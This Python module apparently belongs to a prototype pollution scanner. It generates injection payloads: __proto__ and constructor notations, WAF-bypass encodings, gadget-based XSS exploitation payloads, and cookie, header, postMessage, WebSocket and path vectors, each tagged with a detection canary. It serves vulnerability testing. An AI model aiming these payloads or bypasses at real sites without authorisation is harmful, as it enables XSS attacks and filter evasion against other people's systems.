"""
Payload Generator
-----------------
Generates the full matrix of prototype pollution test payloads:
  - All notation variants (bracket/dot/__proto__/constructor)
  - All WAF bypass encodings
  - Gadget-specific XSS payloads
  - Novel vectors: JSON body, postMessage, WebSocket, cookie, header
"""

from __future__ import annotations

import json
import random
import string
import urllib.parse
from dataclasses import dataclass, field
from pathlib import Path
from typing import Iterator

_DATA_DIR = Path(__file__).parent


def _load(name: str) -> list | dict:
    return json.loads((_DATA_DIR / name).read_text())


# ── Data models ───────────────────────────────────────────────────────────────

@dataclass
class Payload:
    """A single injectable prototype pollution payload."""
    param:          str               # e.g. "__proto__[mpp_a1b2c3]"
    value:          str               # e.g. "mpp_v_9f8e7d"
    vector:         str               # query | hash | post_json | header | cookie | postmessage | websocket
    notation:       str               # bracket_proto | dot_proto | bracket_constructor | ...
    # ── Canary oracle (per-payload, unique) ─────────────────────────────────
    # The property name we expect to land on Object.prototype, and the unique
    # value proving it was *our* payload. The browser oracle checks
    # ({})[canary_key] === canary_value, plus a value-scan on canary_value.
    canary_key:     str = ""          # polluted property name we control ("" = value-scan only)
    canary_value:   str = ""          # unique token; matches `value` for detection payloads
    source_id:      str | None = None # which pp_source library this targets
    gadget_id:      str | None = None # which gadget this aims to trigger
    bypass:         str | None = None # waf bypass technique id
    raw_url_param:  str = ""          # fully-built query string fragment
    is_xss:         bool = False      # True if this is an XSS exploitation payload
    confidence:     str = "confirmed" # confirmed | heuristic | speculative (gadget provenance)
    description:    str = ""

    def to_query_string(self) -> str:
        """Return URL-encoded query string fragment."""
        return urllib.parse.urlencode({self.param: self.value})

    def apply_to_url(self, base_url: str) -> str:
        """Append this payload to a base URL."""
        sep = "&" if "?" in base_url else "?"
        return f"{base_url}{sep}{self.to_query_string()}"


@dataclass
class PayloadSet:
    """Collection of payloads for a single scan target."""
    sentinel:       str
    detection:      list[Payload] = field(default_factory=list)
    exploitation:   list[Payload] = field(default_factory=list)
    waf_bypass:     list[Payload] = field(default_factory=list)
    novel:          list[Payload] = field(default_factory=list)

    @property
    def all(self) -> list[Payload]:
        return self.detection + self.exploitation + self.waf_bypass + self.novel

    def __len__(self) -> int:
        return len(self.all)


# ── Sentinel ──────────────────────────────────────────────────────────────────

def new_sentinel(prefix: str = "pp_") -> str:
    """Generate a unique per-scan sentinel value."""
    return prefix + "".join(random.choices(string.ascii_lowercase + string.digits, k=8))


def _rand(n: int = 6) -> str:
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def new_canary() -> tuple[str, str]:
    """
    Return a (key, value) canary pair for one payload.

    The key is a DOM/URL-safe identifier used as the polluted property name; the
    value is a distinct unique token. The browser oracle confirms pollution when
    ({})[key] === value, or when any Object.prototype property equals value.
    Both halves are unique per payload so a hit is unambiguously attributable.
    """
    return f"mpp{_rand(6)}", f"mpv{_rand(8)}"


# ── Core generator ────────────────────────────────────────────────────────────

class PayloadGenerator:
    """
    Generates the full payload matrix for a scan.

    Usage:
        gen = PayloadGenerator()
        pset = gen.generate(sentinel="pp_abc12345")
        for p in pset.detection:
            print(p.apply_to_url("https://target.com/page"))
    """

    def __init__(self, include_speculative: bool = False) -> None:
        self._pp_sources  = _load("pp_sources.json")
        self._gadgets     = _load("gadgets.json")
        self._vectors     = _load("vectors.json")
        self._waf         = _load("waf_bypasses.json")
        # Speculative gadgets (provably-wrong / obsolete) are excluded by default.
        self._include_speculative = include_speculative

    # ── Public API ────────────────────────────────────────────────────────────

    def generate(self, sentinel: str | None = None) -> PayloadSet:
        sentinel = sentinel or new_sentinel()
        pset = PayloadSet(sentinel=sentinel)

        pset.detection    = list(self._detection_payloads(sentinel))
        pset.exploitation = list(self._exploitation_payloads(sentinel))
        pset.waf_bypass   = list(self._waf_bypass_payloads(sentinel))
        pset.novel        = list(self._novel_payloads(sentinel))

        return pset

    def generate_for_library(self, library_ids: list[str], sentinel: str | None = None) -> PayloadSet:
        """Generate only payloads relevant to detected libraries."""
        sentinel = sentinel or new_sentinel()
        pset = PayloadSet(sentinel=sentinel)

        for source in self._pp_sources:
            if source["id"] in library_ids:
                for raw_p in source.get("payloads", []):
                    pset.detection.append(Payload(
                        param=raw_p["param"].replace("pptest", sentinel),
                        value=sentinel,
                        vector=raw_p.get("vector", "query"),
                        notation=raw_p.get("notation", "bracket_proto"),
                        source_id=source["id"],
                        description=f"{source['library']} — detection",
                    ))

        for gadget in self._gadgets:
            if gadget["id"] in library_ids:
                for g in gadget.get("gadgets", []):
                    for xss in self._vectors.get("xss_payloads", []):
                        pset.exploitation.append(Payload(
                            param=g["payload_param"],
                            value=xss["value"],
                            vector="query",
                            notation="bracket_proto",
                            gadget_id=gadget["id"],
                            is_xss=True,
                            description=f"{gadget['library']} — {g['name']} gadget",
                        ))

        return pset

    # ── Detection payloads (all notations, sentinel value) ───────────────────

    @staticmethod
    def _fill_template(template: str, canary_key: str) -> str:
        """
        Substitute notation placeholders with our canary key. {key}/{key2} become
        the polluted property name; {key1} is a harmless filler; {num} becomes a
        numeric index derived from the canary so it stays unique.
        """
        num_key = str(abs(hash(canary_key)) % 100000)
        return (template
                .replace("{key1}", "mppx")
                .replace("{key2}", canary_key)
                .replace("{key}", canary_key)
                .replace("{num}", num_key))

    def _detection_payloads(self, sentinel: str) -> Iterator[Payload]:
        """
        One payload per notation, each with its own unique canary key+value.
        Value carries no XSS — detection is safe. The oracle confirms via
        ({})[canary_key] === canary_value (or a value-scan on canary_value).
        """
        for notation in self._vectors.get("notations", []):
            if notation.get("vector") == "post_body":
                continue  # Handled separately in novel payloads

            ck, cv = new_canary()
            # For numeric notation the landed key is the numeric index, not ck.
            landed_key = str(abs(hash(ck)) % 100000) if "{num}" in notation["template"] else ck
            param = self._fill_template(notation["template"], ck)

            yield Payload(
                param=param,
                value=cv,
                vector="hash" if notation.get("requires_hash_router") else "query",
                notation=notation["id"],
                canary_key=landed_key,
                canary_value=cv,
                description=notation["description"],
            )

        # Library-specific payloads — swap the placeholder 'pptest' key for our
        # canary key so the oracle can confirm pollution directly.
        for source in self._pp_sources:
            for raw_p in source.get("payloads", []):
                ck, cv = new_canary()
                yield Payload(
                    param=raw_p["param"].replace("pptest", ck),
                    value=cv,
                    vector=raw_p.get("vector", "query"),
                    notation=raw_p.get("notation", "bracket_proto"),
                    canary_key=ck,
                    canary_value=cv,
                    source_id=source["id"],
                    description=f"{source['library']} (CVE: {source.get('cve', 'N/A')})",
                )

    # ── Exploitation payloads (gadget chains → XSS) ──────────────────────────

    @staticmethod
    def _tag_proof(value: str, canary: str) -> str:
        """
        Make an XSS payload's execution attributable: rewrite alert(1) to
        alert('<canary>') and append the canary to external-script URLs, so a
        real gadget firing produces a proof tied to THIS payload (the oracle's
        xss_proof), never confused with the page's own alert().
        """
        v = value.replace("alert(1)", f"alert('{canary}')")
        if "moppscan.test" in v and canary not in v:
            v = v + ("&" if "?" in v else "?") + canary
        return v

    def _exploitation_payloads(self, sentinel: str) -> Iterator[Payload]:
        """
        Combine gadgets with a SMALL set of proof-tagged XSS vectors.

        Previously this produced gadgets × all-xss (~280 payloads, mostly
        redundant). We now emit, per gadget: its reference payload plus two
        generic proof vectors (innerHTML img/onerror and svg/onload), each tagged
        with a unique canary so a fired gadget is attributable.
        """
        generic = [x for x in self._vectors.get("xss_payloads", [])
                   if x.get("id") in ("img_onerror", "svg_onload", "external_script")]

        for gadget in self._gadgets:
            for g in gadget.get("gadgets", []):
                conf = g.get("confidence", gadget.get("confidence", "confirmed"))
                # Skip provably-wrong/obsolete gadgets — they only add false noise.
                if conf == "speculative" and not self._include_speculative:
                    continue
                # Reference payload from the gadget definition (best-known PoC)
                if g.get("payload_value"):
                    ck, cv = new_canary()
                    yield Payload(
                        param=g["payload_param"],
                        value=self._tag_proof(g["payload_value"], cv),
                        vector="query", notation="bracket_proto",
                        canary_value=cv, confidence=conf,
                        gadget_id=gadget["id"], is_xss=True,
                        description=f"{gadget['library']} — {g['name']} (reference payload)",
                    )
                # A couple of generic proof vectors for the same gadget property
                for xss in generic:
                    ck, cv = new_canary()
                    yield Payload(
                        param=g["payload_param"],
                        value=self._tag_proof(xss["value"], cv),
                        vector="query", notation="bracket_proto",
                        canary_value=cv, confidence=conf,
                        gadget_id=gadget["id"], is_xss=True,
                        description=f"{gadget['library']} — {g['name']}: {g['description']}",
                    )

    # ── WAF bypass payloads ───────────────────────────────────────────────────

    def _waf_bypass_payloads(self, sentinel: str) -> Iterator[Payload]:
        """
        Generate all WAF bypass variations for the core detection payloads.
        Applies every encoding/obfuscation technique to __proto__[pptest]=sentinel.
        """
        base_params = [
            ("__proto__[pptest]",          "bracket_proto"),
            ("constructor[prototype][pptest]", "bracket_constructor"),
            ("__proto__.pptest",           "dot_proto"),
        ]

        for technique in self._waf.get("techniques", []):
            tid      = technique["id"]

            # Skip techniques that apply only to POST body
            if technique.get("applies_to") == ["post_body"]:
                continue

            transforms = technique.get("transforms", {})

            for base_param, notation in base_params:
                ck, cv = new_canary()
                seeded = base_param.replace("pptest", ck)
                mutated = seeded

                for original, replacement in transforms.items():
                    mutated = mutated.replace(original, replacement)

                if mutated != seeded:
                    yield Payload(
                        param=mutated,
                        value=cv,
                        vector="query",
                        notation=notation,
                        canary_key=ck,
                        canary_value=cv,
                        bypass=tid,
                        description=f"WAF bypass: {technique['name']} — {technique['description']}",
                    )

    # ── Novel / advanced vectors ──────────────────────────────────────────────

    def _novel_payloads(self, sentinel: str) -> Iterator[Payload]:
        """Novel injection vectors not covered by standard URL params."""

        # JSON POST body (server-side PP — confirmed by the dedicated SSPP engine;
        # here the value-scan canary still applies if reflected client-side).
        ck, cv = new_canary()
        yield Payload(
            param="__proto__",
            value=f'{{"{ck}": "{cv}"}}',
            vector="post_json", notation="json_body",
            canary_key=ck, canary_value=cv,
            description="JSON body: {\"__proto__\": {\"key\": \"value\"}} — server-side PP",
        )
        ck, cv = new_canary()
        yield Payload(
            param="constructor.prototype",
            value=f'{{"{ck}": "{cv}"}}',
            vector="post_json", notation="json_constructor",
            canary_key=ck, canary_value=cv,
            description="JSON body: constructor.prototype — alternate server-side PP",
        )

        # Cookie-based
        ck, cv = new_canary()
        yield Payload(
            param=f"__proto__[{ck}]", value=cv,
            vector="cookie", notation="bracket_proto",
            canary_key=ck, canary_value=cv,
            description="Cookie value PP — targets apps that parse cookies as deep objects",
        )

        # Custom header
        ck, cv = new_canary()
        yield Payload(
            param=f"X-PP-Test: __proto__[{ck}]", value=cv,
            vector="header", notation="bracket_proto",
            canary_key=ck, canary_value=cv,
            description="Header injection PP — targets apps that copy headers to config objects",
        )

        # postMessage
        ck, cv = new_canary()
        yield Payload(
            param=f"__proto__.{ck}", value=cv,
            vector="postmessage", notation="dot_proto",
            canary_key=ck, canary_value=cv,
            description="postMessage PP — targets message handlers that deep-merge event.data",
        )

        # WebSocket
        ck, cv = new_canary()
        yield Payload(
            param=f"__proto__[{ck}]", value=cv,
            vector="websocket", notation="bracket_proto",
            canary_key=ck, canary_value=cv,
            description="WebSocket PP — targets WS handlers that deep-merge JSON messages",
        )

        # Numeric Array.prototype pollution
        for idx in [0, 1, 4, 123]:
            ck, cv = new_canary()
            yield Payload(
                param=f"__proto__[{idx}]", value=cv,
                vector="query", notation="numeric_bracket",
                canary_key=str(idx), canary_value=cv,
                description=f"Array.prototype[{idx}] pollution — component-querystring style",
            )

        # Nested intermediate key (some parsers walk keys recursively)
        ck, cv = new_canary()
        yield Payload(
            param=f"a[__proto__][{ck}]", value=cv,
            vector="query", notation="nested_bracket",
            canary_key=ck, canary_value=cv,
            description="Nested __proto__ in middle position — evades prefix-only filters",
        )

        # constructor via URL path segment (REST APIs)
        ck, cv = new_canary()
        yield Payload(
            param=f"constructor[prototype][{ck}]", value=cv,
            vector="path", notation="bracket_constructor",
            canary_key=ck, canary_value=cv,
            description="REST path segment PP — /api/users/constructor[prototype][admin]=true",
        )

    # ── Convenience: deduplicated flat list ───────────────────────────────────

    def flat(self, sentinel: str | None = None) -> list[Payload]:
        """Return all payloads as a flat deduplicated list."""
        sentinel = sentinel or new_sentinel()
        seen: set[str] = set()
        result: list[Payload] = []

        for p in self.generate(sentinel).all:
            key = f"{p.param}|{p.value}|{p.vector}"
            if key not in seen:
                seen.add(key)
                result.append(p)

        return result
